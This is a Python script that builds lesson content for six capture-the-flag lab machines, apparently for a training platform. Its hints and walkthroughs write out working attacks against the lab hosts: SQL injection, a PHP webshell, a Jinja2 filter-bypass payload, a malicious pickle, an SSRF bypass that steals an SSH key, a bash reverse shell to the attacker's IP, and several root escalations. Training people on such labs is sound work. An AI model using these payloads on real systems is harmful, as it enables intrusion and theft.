#!/usr/bin/env python3
"""Generate content/boxes/<id>.json from readable Python. Re-run after editing.
    python3 scripts/gen_content.py
Markdown with code fences is kept in triple-quoted strings and dumped as valid JSON,
so the web UI can render hints and walkthrough steps without hand-escaping newlines."""
import json
import os

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "..", "content", "boxes")
os.makedirs(OUT, exist_ok=True)


def box(_id, **kw):
    with open(os.path.join(OUT, f"{_id}.json"), "w", encoding="utf-8") as f:
        json.dump(kw, f, indent=2, ensure_ascii=False)
    print("wrote", _id)


box("doorstop",
    tools=[
        {"name": "nmap", "use": "full TCP port + service scan", "cmd": "nmap -sT -sVC -p- TARGET"},
        {"name": "gobuster", "use": "brute-force hidden web paths", "cmd": "gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt"},
        {"name": "curl", "use": "read files the site leaks (robots, notes)", "cmd": "curl -s http://TARGET/robots.txt"},
        {"name": "ssh", "use": "log in with the credential you found", "cmd": "ssh mira@TARGET"},
        {"name": "sudo -l / GTFOBins", "use": "list then abuse your sudo rights", "cmd": "sudo -l"},
    ],
    objectives=[
        "Enumerate a web server for content the owner tried to hide.",
        "Recognise leaked credentials and reuse them over SSH.",
        "Escalate privileges by abusing a single sudo rule (GTFOBins).",
    ],
    concepts=[
        {"term": "robots.txt", "explain": "A file asking crawlers to avoid paths — which tells you exactly where to look."},
        {"term": "Information disclosure", "explain": "Sensitive data exposed by mistake: notes, backups, configs."},
        {"term": "GTFOBins", "explain": "A catalogue of normal binaries that can be abused to break out of restricted contexts or escalate."},
    ],
    hints=[
        {"title": "Finding the way in", "text": "Scan both ports. The web root looks empty, but a crawler is told to stay out of one directory. Read `/robots.txt`."},
        {"title": "That directory", "text": "The disallowed directory holds a staff handover note. Read every file in it. Developers leave onboarding notes with real passwords."},
        {"title": "Becoming root", "text": "After you SSH in, run `sudo -l`. You can run one binary as root with no password. Search its name on GTFOBins for the exact escape."},
    ],
    walkthrough=[
        {"title": "Scan", "body": "```\nnmap -sT -sVC -p- 10.13.37.11\n```\nPorts 22 (SSH) and 80 (HTTP) are open."},
        {"title": "Enumerate the web root", "body": "The homepage is a near-empty placeholder. Check what crawlers are steered away from:\n```\ncurl -s http://10.13.37.11/robots.txt\n```\nIt disallows `/staff-handover/`."},
        {"title": "Read the leaked note", "body": "```\ncurl -s http://10.13.37.11/staff-handover/first-day.txt\n```\nThe note contains `mira` / `Welcome-Doorstop-24`."},
        {"title": "Foothold", "body": "```\nssh mira@10.13.37.11        # password: Welcome-Doorstop-24\ncat ~/user.txt\n```"},
        {"title": "Privilege escalation", "body": "```\nsudo -l\n```\nShows `(root) NOPASSWD: /usr/bin/find`. Per GTFOBins, `find` can execute a command as root:\n```\nsudo find . -maxdepth 0 -exec /bin/sh \\; -quit\ncat /root/root.txt\n```"},
    ])

box("pingback",
    tools=[
        {"name": "nmap", "use": "find the web port (not 80)", "cmd": "nmap -sT -p- TARGET"},
        {"name": "curl", "use": "test the form for command injection", "cmd": "curl -s -X POST http://TARGET:8080/ --data-urlencode 'host=127.0.0.1; id'"},
        {"name": "nc (netcat)", "use": "catch a reverse shell — run on Kali", "cmd": "nc -lvnp 4444"},
        {"name": "ip", "use": "find your Kali IP for the reverse shell", "cmd": "ip -4 addr show eth0 | grep inet"},
        {"name": "find", "use": "hunt SUID binaries for privesc", "cmd": "find / -perm -4000 -type f 2>/dev/null"},
    ],
    objectives=[
        "Identify and exploit OS command injection in a web form.",
        "Upgrade one-shot command execution to an interactive reverse shell.",
        "Escalate using a SUID binary (GTFOBins).",
    ],
    concepts=[
        {"term": "Command injection", "explain": "Untrusted input reaches a shell, letting you append your own commands."},
        {"term": "Reverse shell", "explain": "The target connects back to a listener you run, giving you an interactive shell."},
        {"term": "SUID bit", "explain": "A file that runs with its owner's privileges regardless of who starts it."},
    ],
    hints=[
        {"title": "Find the service", "text": "The web app is not on port 80. Scan all ports; it listens on 8080."},
        {"title": "Abuse the form", "text": "The diagnostics form runs `ping` on your input. Append a second command with `;` — try `127.0.0.1; id`. If you see `uid=`, you have execution as `netops`."},
        {"title": "Get a shell", "text": "Start `nc -lvnp 4444` on Kali, then inject a bash reverse shell pointing at your Kali IP (`ip -4 addr show eth0`)."},
        {"title": "Root it", "text": "Run `find / -perm -4000 -type f 2>/dev/null`. `env` has the SUID bit. GTFOBins: `env /bin/sh -p`."},
    ],
    walkthrough=[
        {"title": "Scan", "body": "```\nnmap -sT -p- 10.13.37.12\nnmap -sT -sVC -p8080 10.13.37.12\n```\nAn HTTP diagnostics app is on 8080."},
        {"title": "Confirm injection", "body": "```\ncurl -s -X POST http://10.13.37.12:8080/ --data-urlencode 'host=127.0.0.1; id'\n```\nThe response includes `uid=1000(netops)` — command injection confirmed."},
        {"title": "Reverse shell", "body": "On Kali:\n```\nnc -lvnp 4444\nip -4 addr show eth0      # note your lab IP, e.g. 10.13.37.x / 172.x\n```\nThen inject (replace IP):\n```\ncurl -s -X POST http://10.13.37.12:8080/ --data-urlencode 'host=x; bash -c \"bash -i >& /dev/tcp/YOUR_KALI_IP/4444 0>&1\"'\n```\nCatch the shell and read `/home/netops/user.txt`."},
        {"title": "Privilege escalation", "body": "```\nfind / -perm -4000 -type f 2>/dev/null\n```\n`/usr/bin/env` is SUID root. Per GTFOBins:\n```\nenv /bin/sh -p\nid        # uid=0\ncat /root/root.txt\n```"},
    ])

box("ledger",
    tools=[
        {"name": "nmap", "use": "port + service scan", "cmd": "nmap -sT -sVC -p- TARGET"},
        {"name": "curl", "use": "confirm SQL injection with a lone quote", "cmd": "curl -s \"http://TARGET/search?q='\""},
        {"name": "sqlmap", "use": "automate dumping the database", "cmd": "sqlmap -u \"http://TARGET/search?q=1\" --batch --dump"},
        {"name": "john", "use": "crack the recovered MD5 hash", "cmd": "john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt"},
        {"name": "ssh", "use": "reuse the cracked password", "cmd": "ssh tomas@TARGET"},
    ],
    objectives=[
        "Confirm and exploit SQL injection in a search parameter.",
        "Extract a hidden table with UNION-based injection.",
        "Crack recovered hashes and reuse the password over SSH.",
        "Escalate via a root cron job your group can modify.",
    ],
    concepts=[
        {"term": "UNION injection", "explain": "Append rows from other tables to the app's own query results."},
        {"term": "sqlite_master", "explain": "SQLite's schema table — reveals table and column names."},
        {"term": "Credential reuse", "explain": "A password cracked from the web app often works for SSH too."},
        {"term": "Cron privesc", "explain": "A root-scheduled script you can edit runs your code as root."},
    ],
    hints=[
        {"title": "Is it injectable?", "text": "Put a single quote in the search box: `/search?q='`. A database error means the input is unsanitised."},
        {"title": "Extract", "text": "The query returns three columns. Use `' UNION SELECT ...-- -` to append rows. List tables via `sqlite_master`, then dump the `staff` table."},
        {"title": "Crack & reuse", "text": "`staff` holds MD5 password hashes. Crack them with rockyou. The finance user's password works over SSH."},
        {"title": "Root it", "text": "On the box, check cron: `cat /etc/cron.d/*`. A root job runs `/opt/ledger/archive.sh`. Check its group and permissions with `ls -l` — your user is in a group that can write it."},
    ],
    walkthrough=[
        {"title": "Confirm SQLi", "body": "```\ncurl -s \"http://10.13.37.13/search?q=%27\"\n```\nReturns a SQLite syntax error."},
        {"title": "Enumerate schema", "body": "Three columns are displayed, so UNION needs three:\n```\ncurl -s \"http://10.13.37.13/search?q=%27 UNION SELECT name,sql,3 FROM sqlite_master-- -\"\n```\nReveals a `staff(username, role, password_md5)` table."},
        {"title": "Dump staff", "body": "```\ncurl -s \"http://10.13.37.13/search?q=%27 UNION SELECT username,role,password_md5 FROM staff-- -\"\n```\nThe `finance` user `tomas` has MD5 `9fd8301ac24fb88e65d9d7cd1dd1b1ec`."},
        {"title": "Crack the hash", "body": "```\necho 9fd8301ac24fb88e65d9d7cd1dd1b1ec > h.txt\njohn --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt h.txt\n```\nCracks to `butterfly`."},
        {"title": "Foothold", "body": "```\nssh tomas@10.13.37.13     # butterfly\ncat ~/user.txt\n```"},
        {"title": "Privilege escalation", "body": "```\ncat /etc/cron.d/ledger-archive     # runs /opt/ledger/archive.sh as root every minute\nls -l /opt/ledger/archive.sh        # -rwxrwx--- root finance  (you are in finance)\nid | grep finance\n```\nAppend a payload and wait for the next minute:\n```\nprintf '\\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\\n' >> /opt/ledger/archive.sh\nsleep 61\n/tmp/rb -p\ncat /root/root.txt\n```"},
    ])

box("parcel",
    tools=[
        {"name": "nmap", "use": "port + service scan", "cmd": "nmap -sT -sVC -p- TARGET"},
        {"name": "curl", "use": "upload a webshell past the filter", "cmd": "curl -F 'photo=@sh.phtml;type=image/png' http://TARGET/"},
        {"name": "curl", "use": "run commands through the webshell", "cmd": "curl -s \"http://TARGET/uploads/sh.phtml?c=id\""},
        {"name": "ssh", "use": "log in with creds from the config", "cmd": "ssh dana@TARGET"},
        {"name": "getcap", "use": "find a capability-based privesc", "cmd": "getcap -r / 2>/dev/null"},
    ],
    objectives=[
        "Bypass a file-upload filter that trusts the client and blocks one extension.",
        "Plant and use a PHP webshell.",
        "Recover credentials from a leftover config file.",
        "Escalate using a Linux capability on an interpreter.",
    ],
    concepts=[
        {"term": "Content-Type spoofing", "explain": "The upload's MIME type is sent by the client, so it can be faked."},
        {"term": ".phtml", "explain": "Apache executes several PHP extensions; blocking only `.php` is insufficient."},
        {"term": "cap_setuid", "explain": "A capability letting a binary change its UID to 0 without being SUID-root."},
    ],
    hints=[
        {"title": "Learn the rules", "text": "Upload a normal PNG. Then note the two checks: it requires an `image/*` Content-Type, and it blocks the `.php` extension (and dotfiles)."},
        {"title": "Bend them", "text": "Both checks are weak. Send Content-Type `image/png` but name your file with an alternate PHP extension Apache still runs, such as `.phtml`."},
        {"title": "Loot", "text": "Your webshell runs as `www-data`. Read the app's database config under `/var/www/config/` — it holds a user's real password. SSH in as that user."},
        {"title": "Root it", "text": "SUID finds nothing useful. Check capabilities: `getcap -r / 2>/dev/null`. A python copy has `cap_setuid`. Use it to set UID 0."},
    ],
    walkthrough=[
        {"title": "Probe the uploader", "body": "A real image uploads fine. A `.php` file, or a non-image Content-Type, is rejected."},
        {"title": "Bypass", "body": "Name the shell `.phtml` and spoof the type:\n```\nprintf '<?php echo shell_exec($_GET[\"c\"]); ?>' > sh.phtml\ncurl -F 'photo=@sh.phtml;type=image/png' http://10.13.37.14/\n```\nThe response gives the saved path under `/uploads/`."},
        {"title": "Webshell", "body": "```\ncurl -s 'http://10.13.37.14/uploads/sh.phtml?c=id'          # uid=33(www-data)\ncurl -s 'http://10.13.37.14/uploads/sh.phtml?c=cat+/var/www/config/db.php'\n```\nLeaks `dana` / `Tr4ck-Every-Parcel!`."},
        {"title": "Foothold", "body": "```\nssh dana@10.13.37.14      # Tr4ck-Every-Parcel!\ncat ~/user.txt\n```"},
        {"title": "Privilege escalation", "body": "```\ngetcap -r / 2>/dev/null\n```\nShows `/opt/tools/python3 cap_setuid=ep`:\n```\n/opt/tools/python3 -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'\ncat /root/root.txt\n```"},
    ])

box("cipherline",
    tools=[
        {"name": "nmap", "use": "find the API port (8000)", "cmd": "nmap -sT -p- TARGET"},
        {"name": "curl", "use": "get a guest token from the API", "cmd": "curl -s -X POST http://TARGET:8000/api/login -H 'content-type: application/json' -d '{\"username\":\"guest\",\"password\":\"guest\"}'"},
        {"name": "hashcat", "use": "crack the JWT signing secret", "cmd": "hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt"},
        {"name": "python3 (PyJWT)", "use": "forge an admin token once you know the secret", "cmd": "python3 -c \"import jwt;print(jwt.encode({'role':'admin','user':'guest'},'SECRET',algorithm='HS256'))\""},
        {"name": "curl", "use": "send the SSTI payload to the admin endpoint", "cmd": "curl -s -X POST http://TARGET:8000/api/admin/preview -H \"Authorization: Bearer TOKEN\" -H 'content-type: application/json' -d @payload.json"},
    ],
    objectives=[
        "Forge a JWT after discovering a weak signing secret.",
        "Achieve SSTI through a block-list filter using encoding.",
        "Pivot to a root-owned local service via insecure deserialization.",
    ],
    concepts=[
        {"term": "HS256 secret", "explain": "A shared key signs the token; if guessable, you can forge any claims."},
        {"term": "Filter bypass", "explain": "A block list checks literal text, so hex-encode forbidden characters/words."},
        {"term": "pickle RCE", "explain": "Python unpickling runs code via __reduce__; feeding it to a root worker is root RCE."},
    ],
    hints=[
        {"title": "The token", "text": "Log in as guest (`guest`/`guest`) to get a JWT. Decode the payload — you want `role: admin`. The secret is a short, common word; crack it with hashcat mode 16500 or guess it."},
        {"title": "Forge", "text": "With the secret, mint a token with `role: admin` and call `/api/admin/preview`."},
        {"title": "SSTI", "text": "`{{ 7*7 }}` proves Jinja2 SSTI, but the filter blocks `__`, `import`, `popen`, `config`, `self`, `subprocess`. Encode underscores as `\\x5f` and build attribute names so the banned words never appear literally. Use `os.system` for a reverse shell (output is not returned)."},
        {"title": "Root it", "text": "As `render`, a worker listens on `127.0.0.1:7000` and unpickles whatever you POST to `/job`. Build a pickle whose `__reduce__` runs a command, base64 it, and send it — the worker runs as root."},
    ],
    walkthrough=[
        {"title": "Crack the secret / forge admin", "body": "```\ncurl -s -X POST http://10.13.37.15:8000/api/login -H 'content-type: application/json' -d '{\"username\":\"guest\",\"password\":\"guest\"}'\n```\nTake the token and crack the HS256 secret:\n```\necho '<token>' > jwt.txt\nhashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt\n```\nIt is `chocolate`. Forge an admin token (Python):\n```\nimport jwt; print(jwt.encode({'user':'guest','role':'admin'}, 'chocolate', algorithm='HS256'))\n```"},
        {"title": "SSTI through the filter", "body": "`{{ 7*7 }}` returns 49. The filter blocks obvious words, so encode them. A working payload (underscores as \\x5f, no banned word literal) reaching os.system:\n```\n{{ cycler|attr('\\x5f\\x5finit\\x5f\\x5f')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('get')('\\x5f\\x5fbuiltins\\x5f\\x5f')|attr('get')('\\x5f\\x5fimport\\x5f\\x5f')('os')|attr('system')('CMD') }}\n```\nSend it as the `template` field with your admin Bearer token; set `CMD` to a reverse shell to land as `render`, then read `/home/render/user.txt`."},
        {"title": "Privilege escalation (pickle)", "body": "From your `render` shell, build and send a pickle to the root worker:\n```\npython3 -c 'import pickle,base64,os;\\nclass E:\\n def __reduce__(self): return (os.system,(\"cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\",))\\nprint(base64.b64encode(pickle.dumps(E())).decode())' > p.b64\ncurl -s --data-binary @p.b64 http://127.0.0.1:7000/job\n/tmp/rb -p\ncat /root/root.txt\n```"},
    ])

box("vaultline",
    tools=[
        {"name": "nmap", "use": "port + service scan", "cmd": "nmap -sT -sVC -p- TARGET"},
        {"name": "curl", "use": "SSRF past the filter to the internal agent", "cmd": "curl -s -X POST http://TARGET/ --data-urlencode 'url=http://127.1:9000/files/deploy_key'"},
        {"name": "ssh2john", "use": "convert the encrypted key to a crackable hash", "cmd": "ssh2john deploy_key > k.hash"},
        {"name": "john", "use": "crack the key passphrase", "cmd": "john --wordlist=/usr/share/wordlists/rockyou.txt k.hash"},
        {"name": "ssh", "use": "log in with the key + passphrase", "cmd": "ssh -i deploy_key deploy@TARGET"},
        {"name": "find", "use": "locate the SUID binary to PATH-hijack", "cmd": "find / -perm -4000 -type f 2>/dev/null"},
    ],
    objectives=[
        "Bypass an SSRF host filter to reach an internal service.",
        "Steal and crack an encrypted SSH private key.",
        "Escalate by hijacking PATH against a SUID binary.",
    ],
    concepts=[
        {"term": "SSRF", "explain": "The server fetches a URL you control, reaching internal services you cannot."},
        {"term": "Loopback aliases", "explain": "127.1, decimal and octal forms all resolve to 127.0.0.1, bypassing text filters."},
        {"term": "PATH hijack", "explain": "A root program calling a command by name runs your look-alike if it comes first in PATH."},
    ],
    hints=[
        {"title": "Understand the filter", "text": "The preview fetches external URLs but blocks internal ones by comparing the hostname text against a list (`localhost`, `127.0.0.1`, ...). It never resolves the name first."},
        {"title": "Bypass", "text": "Use a different string that still resolves to loopback: `http://127.1:9000/`. The internal deploy agent on port 9000 serves an SSH key at `/files/deploy_key`."},
        {"title": "Use the key", "text": "The key is encrypted. Crack the passphrase: `ssh2john deploy_key > k.hash; john --wordlist=rockyou.txt k.hash`. Then SSH as `deploy`."},
        {"title": "Root it", "text": "Find SUID binaries. `vault-backup` runs `tar` without a full path, as root. Put a malicious `tar` first in PATH and run it."},
    ],
    walkthrough=[
        {"title": "Find the SSRF", "body": "Port 80 hosts a link-preview form. It rejects `http://127.0.0.1:9000/` as internal."},
        {"title": "Bypass & steal the key", "body": "```\ncurl -s -X POST http://10.13.37.16/ --data-urlencode 'url=http://127.1:9000/files/deploy_key'\n```\nReturns an encrypted RSA private key. Save it as `deploy_key`."},
        {"title": "Crack the passphrase", "body": "```\nchmod 600 deploy_key\nssh2john deploy_key > k.hash\njohn --wordlist=/usr/share/wordlists/rockyou.txt k.hash\n```\nPassphrase is `liverpool`."},
        {"title": "Foothold", "body": "```\nssh -i deploy_key deploy@10.13.37.16      # passphrase: liverpool\ncat ~/user.txt\n```"},
        {"title": "Privilege escalation (PATH hijack)", "body": "```\nfind / -perm -4000 -type f 2>/dev/null     # /usr/local/bin/vault-backup\nstrings /usr/local/bin/vault-backup | grep tar   # calls 'tar' by name as root\ncd /tmp\nprintf '#!/bin/sh\\ncp /bin/bash /tmp/rb; chmod 4755 /tmp/rb\\n' > tar\nchmod +x tar\nPATH=/tmp:$PATH /usr/local/bin/vault-backup\n/tmp/rb -p\ncat /root/root.txt\n```"},
    ])
print("done")
